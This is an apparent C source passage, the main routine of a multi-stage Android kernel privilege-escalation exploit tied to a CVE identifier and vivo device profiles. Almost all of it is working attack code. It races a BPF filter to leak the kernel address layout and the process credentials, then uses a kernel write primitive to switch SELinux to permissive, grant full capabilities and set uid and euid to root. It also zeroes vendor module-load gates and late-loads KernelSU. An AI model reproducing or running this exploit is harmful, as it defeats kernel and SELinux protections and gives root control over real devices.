            profile_path = argv[++i];
        else if (!strncmp(argv[i], "--profile=", 10))
            profile_path = argv[i] + 10;
        else {
            fprintf(stderr, "usage: %s [--profile PATH]\n", argv[0]);
            return 1;
        }
    }
    if (!profile_path) {
        profile_path = getenv(CVE143204_PROFILE_ENV);
        if (!profile_path || !profile_path[0])
            profile_path = CVE143204_PROFILE_DEFAULT;
    }
    if (cve143204_profile_load(profile_path, &g_prof, perr, sizeof(perr)) !=
        0) {
        fprintf(stderr, "[-] profile load failed: %s\n", perr);
        return 1;
    }
    if (cve143204_profile_check_runtime(&g_prof, perr, sizeof(perr)) != 0) {
        fprintf(stderr, "[-] profile runtime check failed: %s\n", perr);
        return 1;
    }
    if (profile_geometry_check() != 0) {
        fprintf(stderr, "[-] profile geometry does not fit the chain\n");
        return 1;
    }
    printf("[*] profile=%s release=%s label=\"%s\" verified=%u\n",
           profile_path, g_prof.release, g_prof.label, g_prof.verified);
    g_deadline_ns = now_ns() + (uint64_t)GLOBAL_RUNTIME_SEC * 1000000000ULL;

    CPU_ZERO(&allowed);
    if (sched_getaffinity(0, sizeof(allowed), &allowed) != 0) {
        perror("sched_getaffinity");
        return 1;
    }
    for (cpu = 0; cpu < CPU_SETSIZE; cpu++) {
        if (!CPU_ISSET(cpu, &allowed))
            continue;
        if (old_cpu < 0)
            old_cpu = cpu;
        else if (morph_cpu < 0)
            morph_cpu = cpu;
        else if (v_cpu < 0)
            v_cpu = cpu;
        else if (q_cpu < 0)
            q_cpu = cpu;
        count++;
    }
    if (count < 4) {
        fprintf(stderr, "[-] need 4 CPUs, have %d\n", count);
        return 1;
    }
    cpus[0] = q_cpu;
    cpus[1] = v_cpu;
    cpus[2] = morph_cpu;
    cpus[3] = old_cpu;
    printf("[*] cpus old=%d morph=%d v=%d q=%d\n", old_cpu, morph_cpu, v_cpu,
           q_cpu);
    probe_env();
    g_hot_insns = pick_hot_insns(HOT_X_DIVS);
    if (g_hot_insns == 0U) {
        fprintf(stderr, "[-] no attachable hot filter length\n");
        printf("FILTER_FAIL\n");
        fflush(stdout);
        for (;;)
            pause();
    }
    printf("[*] hot filter insns=%u (max %u)\n", g_hot_insns, BPF_MAXINSNS);
    filter = build_hot_filter(HOT_X_DIVS, g_hot_insns);
    if (!filter) {
        fprintf(stderr, "[-] filter build failed\n");
        printf("FILTER_FAIL\n");
        fflush(stdout);
        for (;;)
            pause();
    }
    if (getenv("UAR_POST_SH") == NULL && resolve_manager() != 0)
        sb_log("[*] manager resolve failed pkg=%s\n", g_mgr_pkg);

    /* Stage A: KASLR leak — sweep the timing knobs over all 4 CPU
     * rotations (16 delays x 3 leads x 4 qlags x 2 vlags = 384). */
    {
        static const unsigned int sweep_delays[16] = {
            3, 4, 5, 6, 7, 8, 9, 10, 12, 14, 16, 18, 20, 24, 28, 32
        };
        static const uint64_t sweep_leads[5] = { 0, 10000, 30000, 100000,
                                                 300000 };
        static const uint64_t sweep_qlags[4] = { 0, 2000, 10000, 50000 };
        static const uint64_t sweep_vlags[3] = { 0, 2000, 20000 };

    /* 9.683（ExtractKit）: UAR_LEAK_SWEEP_MAX 可缩短横扫，用于在真机上快速
     * 区分「门禁全灭」与「时序未收敛」；默认仍是完整 384 组。 */
    unsigned int sweep_max = 384U;
    {
        const char *sm = getenv("UAR_LEAK_SWEEP_MAX");
        long sv = sm != NULL && *sm != 0 ? strtol(sm, NULL, 10) : 0;

        if (sv > 0 && sv < (long)sweep_max)
            sweep_max = (unsigned int)sv;
    }

    printf("[*] leak schedule: 16 delays x 5 leads x 4 qlags x 3 vlags x 4"
           " cpu rotations, max=%u, filter=%u insns\n",
           sweep_max, g_hot_insns);
    for (i = 0; i < sweep_max && !stopping(); i++) {
        int oc = old_cpu, mc = morph_cpu, vc = v_cpu, qc = q_cpu;
        int rot = i & 3;
        unsigned int tidx = (i * 97U) % 960U;
        unsigned int delay = sweep_delays[tidx & 15U];
        uint64_t lead = sweep_leads[(tidx / 16U) % 5U];
        uint64_t qlag = sweep_qlags[(tidx / 80U) % 4U];
        uint64_t vlag = sweep_vlags[(tidx / 320U) % 3U];

        if (rot == 1) {
            oc = morph_cpu;
            mc = v_cpu;
            vc = q_cpu;
            qc = old_cpu;
        } else if (rot == 2) {
            oc = v_cpu;
            mc = q_cpu;
            vc = old_cpu;
            qc = morph_cpu;
        } else if (rot == 3) {
            oc = q_cpu;
            mc = old_cpu;
            vc = morph_cpu;
            qc = v_cpu;
        }
        if ((i & 31U) == 0)
            printf("[*] leak sweep %u/%u (delay=%u lead=%" PRIu64
                   " qlag=%" PRIu64 " vlag=%" PRIu64 ")\n",
                   i, sweep_max, delay, lead, qlag, vlag);
        if (run_leak_stage(&lst, i,
                           &(struct race_cfg){
                               .delay_us = delay,
                               .lead_ns = lead,
                               .q_lag_ns = qlag,
                               .v_lag_ns = vlag,
                               .port_offset = (uint16_t)((i & 0x7ffU) * 32U),
                           },
                           filter, oc, mc, vc, qc, &slide)) {
            leaked = true;
            break;
        }
        /* 9.684（ExtractKit）: 建连前置失败是确定性的，连续 16 组都建不出来
         * 就没必要把 384 组跑完，直接收敛成一条结论。 */
        if (g_aux_fail >= AUX_FAIL_LIMIT) {
            printf("[!] aux pair failing at %s (errno=%d, %u in a row);"
                   " stop sweep after %u tries\n",
                   g_step, g_last_aux_err, g_aux_fail, i + 1U);
            break;
        }
    }
    if (!leaked)
        printf("[!] leak sweep exhausted: tries=%u race_err=%u no_hazard=%u "
               "max=%u gate_miss=%u usable=%u\n",
               g_leak_tries, g_leak_err, g_leak_nohazard, sweep_max,
               g_gate_misses, g_gate_usable);
    }
    if (!leaked) {
        printf("LEAK_FAIL\n");
        fflush(stdout);
        for (;;)
            pause();
    }
    sb_log("[+] KASLR slide=%#" PRIx64 "\n", slide);

    /* Cred leak: binder_proc (kmalloc-1k) reclaim of the freed aux B page;
     * sq_creds-like proc->cred is read from B[1024*k]. */
    uint64_t cred = 0;
    bool got_cred = false;
    {
        static const unsigned int sweep_delays[16] = {
            3, 4, 5, 6, 7, 8, 9, 10, 12, 14, 16, 18, 20, 24, 28, 32
        };
        static const uint64_t sweep_leads[5] = { 0, 10000, 30000, 100000,
                                                 300000 };
        static const uint64_t sweep_qlags[4] = { 0, 2000, 10000, 50000 };
        static const uint64_t sweep_vlags[3] = { 0, 2000, 20000 };
        unsigned int pctr = 0;

        for (i = 0; i < 384U && !stopping(); i++) {
            int oc = old_cpu, mc = morph_cpu, vc = v_cpu, qc = q_cpu;
            int rot = i & 3;
            unsigned int tidx = (i * 97U) % 960U;
            unsigned int delay = sweep_delays[tidx & 15U];
            uint64_t lead = sweep_leads[(tidx / 16U) % 5U];
            uint64_t qlag = sweep_qlags[(tidx / 80U) % 4U];
            uint64_t vlag = sweep_vlags[(tidx / 320U) % 3U];
            struct race_cfg rcfg;
            struct leak_stage clst;
            unsigned int slot = 400U + (pctr++ % 600U);

            if (rot == 1) {
                oc = morph_cpu;
                mc = v_cpu;
                vc = q_cpu;
                qc = old_cpu;
            } else if (rot == 2) {
                oc = v_cpu;
                mc = q_cpu;
                vc = old_cpu;
                qc = morph_cpu;
            } else if (rot == 3) {
                oc = q_cpu;
                mc = old_cpu;
                vc = morph_cpu;
                qc = v_cpu;
            }
            memset(&rcfg, 0, sizeof(rcfg));
            rcfg.attempts = 1;
            rcfg.delay_us = delay;
            rcfg.lead_ns = lead;
            rcfg.q_lag_ns = qlag;
            rcfg.v_lag_ns = vlag;
            rcfg.port_offset = (uint16_t)(slot * 32U);
            if ((i & 15U) == 0)
                sb_log("[*] cred sweep %u (delay=%u lead=%" PRIu64
                       " qlag=%" PRIu64 " vlag=%" PRIu64 ")\n",
                       i, delay, lead, qlag, vlag);
            if (run_cred_leak_stage(&clst, &rcfg, filter, oc, mc, vc, qc,
                                    &cred)) {
                got_cred = true;
                break;
            }
        }
    }
    if (!got_cred) {
        printf("CRED_LEAK_FAIL\n");
        fflush(stdout);
        for (;;)
            pause();
    }
    sb_log("[+] cred=%#" PRIx64 "\n", cred);

    /* Late-load prep: SELinux -> Permissive (selinux_state enforcing word
     * 0x101 -> 0x100, delta 1) for tracefs kprobes, mount and finit. */
    if (!do_stage_b_write(slide,
                          g_prof.sym_selinux_state + slide +
                              g_prof.selinux_enforcing_off,
                          1U, "selinux_state->permissive", filter, cpus)) {
        sb_log("WRITE_FAIL selinux_state\n");
        for (;;)
            pause();
    }
    {
        int efd = open("/sys/fs/selinux/enforce", O_RDONLY);
        char eb = '?';

        if (efd >= 0) {
            (void)!read(efd, &eb, 1);
            close(efd);
        }
        sb_log("[*] selinux enforce=%c\n", eb);
        if (eb != '0') {
            sb_log("VERIFY_FAIL selinux en=%c\n", eb);
            for (;;)
                pause();
        }
        sb_log("[+] write ok: selinux_state->permissive\n");
    }

    /* Write #2: cap_effective.lo = 0xffffffff.  With SELinux permissive
     * this unlocks tracefs kprobe events, i.e. an arbitrary kernel read
     * that verifies every later reclaim before the destructive purge. */
    if (!do_stage_b_write(slide, cred + g_prof.cred_cap_effective_off, 1U,
                          "cred->cap_effective.lo", filter, cpus)) {
        sb_log("WRITE_FAIL cred->cap_effective.lo\n");
        for (;;)
            pause();
    }
    {
        uint64_t ce = read_cap_eff();

        sb_log("    CapEff now=%#" PRIx64 "\n", ce);
        if (ce != UINT64_C(0xffffffff)) {
            sb_log("VERIFY_FAIL cred_caps=%#" PRIx64 "\n", ce);
            for (;;)
                pause();
        }
        sb_log("[+] write ok: cred->cap_effective.lo\n");
    }
    {
        uint64_t t = cred + g_prof.cred_cap_effective_off, val = 0;

        if (kread_addrs(&t, 1, &val) != 0 || val != UINT64_C(0xffffffff)) {
            sb_log("VERIFY_FAIL kread smoke val=%#" PRIx64 "\n", val);
            for (;;)
                pause();
        }
        g_sb_prepurge = stageb_verify_reclaim;
        sb_log("[+] kread ready; pre-purge reclaim verification armed\n");
    }

    /* Read-only peek at the vivo sys-exit tracepoint registration
     * (clearing the 64-bit funcs pointer needs an atomic 64-bit store;
     * two 32-bit subtracts leave a wild pointer that every syscall
     * exit would dereference, so it is only observed here). */
    if (g_prof.phle_kobj_delta) {
        uint64_t tpa = g_prof.sym_tracepoint_sys_exit + slide +
                       g_prof.tracepoint_funcs_off;
        uint64_t tpv = 0, fv = 0;

        if (kread_addrs(&tpa, 1, &tpv) != 0) {
            sb_log("VERIFY_FAIL tp funcs read\n");
            for (;;)
                pause();
        }
        if (tpv && kread_addrs(&tpv, 1, &fv) != 0)
            fv = 0;
        sb_log("[*] sys_exit tp funcs=%#" PRIx64 " func=%#" PRIx64 "\n",
               tpv, fv);
    }

    /* Verified in-place cred edits via sock_ofree (each word is the 32-bit
     * subtract primitive; the verifier confirms the fake sk_buff at the
     * stale RB node before each purge, so a reclaim miss abandons the
     * victim and retries instead of crashing).  uid/gid fields are
     * 2000=0x7d0 -> delta 0x7d0.  We avoid setresuid/setresgid: those
     * syscalls panic this kernel with the hacked cap_effective state. */
    {
        struct ident_goal {
            uint64_t off;
            uint32_t delta;
            const char *name;
            int what; /* 0 uid, 1 euid, 2 securebits */
        } goals[3];
        unsigned int g, ng = 0;
        int sb0 = prctl(PR_GET_SECUREBITS);

        goals[ng].off = g_prof.cred_uid_off;
        goals[ng].delta = 2000U;
        goals[ng].name = "cred->uid";
        goals[ng].what = 0;
        ng++;
        goals[ng].off = g_prof.cred_euid_off;
        goals[ng].delta = 2000U;
        goals[ng].name = "cred->euid";
        goals[ng].what = 1;
        ng++;
        sb_log("[*] securebits=%d\n", sb0);
        if (sb0 != 0) {
            goals[ng].off = g_prof.cred_securebits_off;
            goals[ng].delta = (uint32_t)sb0;
            goals[ng].name = "cred->securebits";
            goals[ng].what = 2;
            ng++;
        }
        for (g = 0; g < ng; g++) {
            if (!do_stage_b_write(slide, cred + goals[g].off,
                                  goals[g].delta, goals[g].name, filter,
                                  cpus)) {
                sb_log("WRITE_FAIL %s\n", goals[g].name);
                for (;;)
                    pause();
            }
            if (goals[g].what == 0 && getuid() != 0) {
                sb_log("VERIFY_FAIL uid=%d\n", (int)getuid());
                for (;;)
                    pause();
            }
            if (goals[g].what == 1 && geteuid() != 0) {
                sb_log("VERIFY_FAIL euid=%d\n", (int)geteuid());
                for (;;)
                    pause();
            }
            if (goals[g].what == 2 && prctl(PR_GET_SECUREBITS) != 0) {
                sb_log("VERIFY_FAIL securebits=%d\n",
                       prctl(PR_GET_SECUREBITS));
                for (;;)
                    pause();
            }
            sb_log("[+] write ok: %s\n", goals[g].name);
        }
    }

    sb_log("uid=%d euid=%d gid=%d egid=%d CapEff=%#" PRIx64 "\n",
           (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid(),
           read_cap_eff());
    write_root_proof();
    {
        struct stat st;

        if (stat("/data/local/tmp/root_proof", &st) == 0)
            sb_log("root_proof owner uid=%d gid=%d\n", (int)st.st_uid,
                   (int)st.st_gid);
    }
    sb_log("[*] early exec probe:\n");
    dump_cmd("  ex0| ", "id; grep -E '^(Uid|Gid|Cap)' /proc/self/status");

    /* --- 99490 (PD2505 6.12.58) late-load stages --- */
    {
        uint64_t nhle_rt = g_prof.sym_module_notify_list + slide +
                           g_prof.module_notify_head_off;
        uint64_t phle_addr = 0, phle_val = 0, nhle_val = 0;

        if (gateleak(&phle_addr, &phle_val) != 0) {
            sb_log("GATE_FAIL gateleak\n");
            for (;;)
                pause();
        }
        if (kread_addrs(&nhle_rt, 1, &nhle_val) != 0) {
            sb_log("GATE_FAIL kread nhle\n");
            for (;;)
                pause();
        }
        sb_log("[*] gate: phle=%#" PRIx64 " orig=%#" PRIx64
               " nhle=%#" PRIx64 " orig=%#" PRIx64 "\n",
               phle_addr, phle_val, nhle_rt, nhle_val);

        /* Zero both vivo module-load gate words; the primitive subtracts,
         * so delta = old word (skipped when already zero). */
        {
            struct gate_goal {
                uint64_t target;
                uint32_t delta;
                const char *name;
            } gg[4];

            gg[0].target = phle_addr;
            gg[0].delta = (uint32_t)phle_val;
            gg[0].name = "phle.lo";
            gg[1].target = phle_addr + 4;
            gg[1].delta = (uint32_t)(phle_val >> 32);
            gg[1].name = "phle.hi";
            gg[2].target = nhle_rt;
            gg[2].delta = (uint32_t)nhle_val;
            gg[2].name = "nhle.lo";
            gg[3].target = nhle_rt + 4;
            gg[3].delta = (uint32_t)(nhle_val >> 32);
            gg[3].name = "nhle.hi";
            for (i = 0; i < 4; i++) {
                if (gg[i].delta == 0) {
                    sb_log("[*] gate %s already zero\n", gg[i].name);
                    continue;
                }
                if (!do_stage_b_write(slide, gg[i].target, gg[i].delta,
                                      gg[i].name, filter, cpus)) {
                    sb_log("WRITE_FAIL %s\n", gg[i].name);
                    for (;;)
                        pause();
                }
            }
        }
        {
            uint64_t addrs[2], vals[2];

            addrs[0] = phle_addr;
            addrs[1] = nhle_rt;
            if (kread_addrs(addrs, 2, vals) != 0 || vals[0] || vals[1]) {
                sb_log("GATE_FAIL verify phle=%#" PRIx64 " nhle=%#" PRIx64
                       "\n", vals[0], vals[1]);
                for (;;)
                    pause();
            }
            sb_log("[+] gates zeroed\n");
        }

        /* cap_bset -> 0xffffffffffffffff so execve as euid 0 recomputes
         * permitted/effective from bset (99490 exec-keeps-caps shape). */
        {
            uint64_t cb0 = read_status_cap("CapBnd:");
            uint32_t dlo = (uint32_t)((uint32_t)cb0 - 0xffffffffU);
            uint32_t dhi =
                (uint32_t)((uint32_t)(cb0 >> 32) - 0xffffffffU);

            sb_log("[*] CapBnd before=%#" PRIx64 "\n", cb0);
            if (dlo &&
                !do_stage_b_write(slide,
                                  cred + g_prof.cred_cap_bset_off, dlo,
                                  "cred->cap_bset.lo", filter, cpus)) {
                sb_log("WRITE_FAIL cred->cap_bset.lo\n");
                for (;;)
                    pause();
            }
            if (dhi &&
                !do_stage_b_write(slide,
                                  cred + g_prof.cred_cap_bset_off + 4U,
                                  dhi, "cred->cap_bset.hi", filter,
                                  cpus)) {
                sb_log("WRITE_FAIL cred->cap_bset.hi\n");
                for (;;)
                    pause();
            }
            cb0 = read_status_cap("CapBnd:");
            sb_log("[*] CapBnd after=%#" PRIx64 "\n", cb0);
            if (cb0 != UINT64_C(0xffffffffffffffff)) {
                sb_log("VERIFY_FAIL capbnd=%#" PRIx64 "\n", cb0);
                for (;;)
                    pause();
            }
        }

        if (getenv("UAR_POST_SH") == NULL) {
            /* Private mount ns: live kallsyms view (link + slide) and a
             * writable kptr_restrict dummy for the stock ksud. */
            if (build_live_kallsyms(slide) != 0) {
                sb_log("VIEW_FAIL ksyms build\n");
                for (;;)
                    pause();
            }
            {
                int fd = open(KPTR_DUMMY_PATH, O_WRONLY | O_CREAT | O_TRUNC,
                              0644);
    
                if (fd >= 0) {
                    (void)!write(fd, "2", 1);
                    close(fd);
                }
            }
            if (setup_view_ns() != 0) {
                sb_log("VIEW_FAIL ns\n");
                for (;;)
                    pause();
            }
            if (!g_ksud_path[0]) {
                sb_log("VIEW_FAIL no ksud\n");
                for (;;)
                    pause();
            }
            sb_log("[*] manager=%s ksud=%s\n", g_mgr_pkg, g_ksud_path);
        }
        sb_log("[*] exec caps probe:\n");
        dump_cmd("  ex| ", "id; grep -E '^(Uid|Gid|Cap)' /proc/self/status");
        {
            int live = ksu_late_load();

            sb_log("LATE_LOAD_END live=%d\n", live);
        }
    }
    for (;;)
        pause();
}
